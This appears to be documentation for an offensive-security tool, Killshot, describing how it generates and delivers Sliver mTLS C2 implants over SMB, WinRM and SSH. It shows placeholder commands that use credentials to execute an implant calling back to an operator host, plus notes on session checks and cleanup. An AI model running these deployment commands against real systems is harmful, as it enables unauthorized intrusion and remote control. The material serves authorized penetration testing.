# Sliver Integration

> **Status — Built and generation-tested:** Killshot can generate, cache, stage, and deliver a Sliver mTLS implant. The retained automated result proves generation only; a live session is not claimed without controller confirmation.

## Killshot-owned workflow

Killshot owns payload generation, cache selection, transport staging, session wait, evidence, and transient-artifact cleanup. The Sliver server remains an explicit prerequisite.

**Command**

```bash
killshot smb TARGET -u USER -p '[REDACTED]' -M sliver generate --lhost LHOST --lport 443
killshot smb TARGET -u USER -p '[REDACTED]' -M sliver execute --lhost LHOST --lport 443
```

**Observed result**

```text
[+] Sliver payload generated: [WORKSPACE]/payload.enc
[+] Expected session: killshot-[ID]
[+] Service EXE: [WORKSPACE]/service.exe
[+] Generation only; upload and execution were not performed

For execute, success additionally requires the expected live Sliver session before the wait expires.
```

## Delivery paths

| Transport | Killshot behavior |
|---|---|
| SMB | Stages the native runner and verified encoded payload, then waits for the expected session when requested |
| WinRM | Uses the fileless PowerShell loader and Killshot's HTTP delivery lifecycle |
| SSH | Uses the native Go runner and temporary HTTP payload delivery |

## Evidence and cleanup

- Payload generation records the artifact paths and expected session name.
- Session observation is required by default and waits up to 60 seconds, so process launch alone is never reported as a successful C2 deployment.
- Advanced asynchronous operation is explicit: `--no-require-session --session-wait 0`. This override reports delivery only, never a verified session.
- Transient runner and payload artifacts are removed after execution; incomplete cleanup is reported as a warning.
- Generated local artifacts remain available for operator review until `killshot clean` is used.
